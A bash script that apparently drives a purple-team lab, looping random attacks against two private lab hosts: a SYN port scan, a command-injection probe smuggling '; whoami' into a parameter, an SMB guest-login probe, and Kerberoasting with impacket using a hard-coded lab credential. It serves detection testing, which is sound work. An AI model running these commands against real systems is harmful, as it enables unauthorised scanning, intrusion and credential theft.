#!/bin/bash
TARGET_DC="172.20.20.10"
TARGET_WEB="172.20.20.20"

echo "========================================================================"
echo " [CHAOS DAEMON] Continuous Purple Teaming Background Engine"
echo " Simulates continuous periodic adversary actions (Press Ctrl+C to stop)"
echo "========================================================================"

COUNT=1
while true; do
    TIMESTAMP=$(date "+%Y-%m-%d %H:%M:%S")
    ACTION=$(( ( RANDOM % 4 ) + 1 ))

    echo "[$TIMESTAMP] [Cycle $COUNT] Running automated simulation step..."

    case $ACTION in
        1)
            echo "  -> Executing SYN port scan against DC..."
            nmap -sS -p 88,445,389 --max-retries 1 -T4 $TARGET_DC > /dev/null 2>&1
            ;;
        2)
            echo "  -> Triggering web injection probe..."
            curl -s -G "http://$TARGET_WEB/" --data-urlencode "host=127.0.0.1; whoami" > /dev/null 2>&1
            ;;
        3)
            echo "  -> Probing SMB shares..."
            netexec smb $TARGET_DC -u guest -p "" > /dev/null 2>&1
            ;;
        4)
            echo "  -> Querying Kerberos SPN tickets..."
            python3 -m impacket.examples.GetUserSPNs "PURPLE.LAB/jdoe:Summer2026!" -request -dc-ip $TARGET_DC > /dev/null 2>&1 || true
            ;;
    esac

    echo "  [+] Action logged. Sleeping 20 seconds before next action..."
    sleep 20
    COUNT=$((COUNT + 1))
done
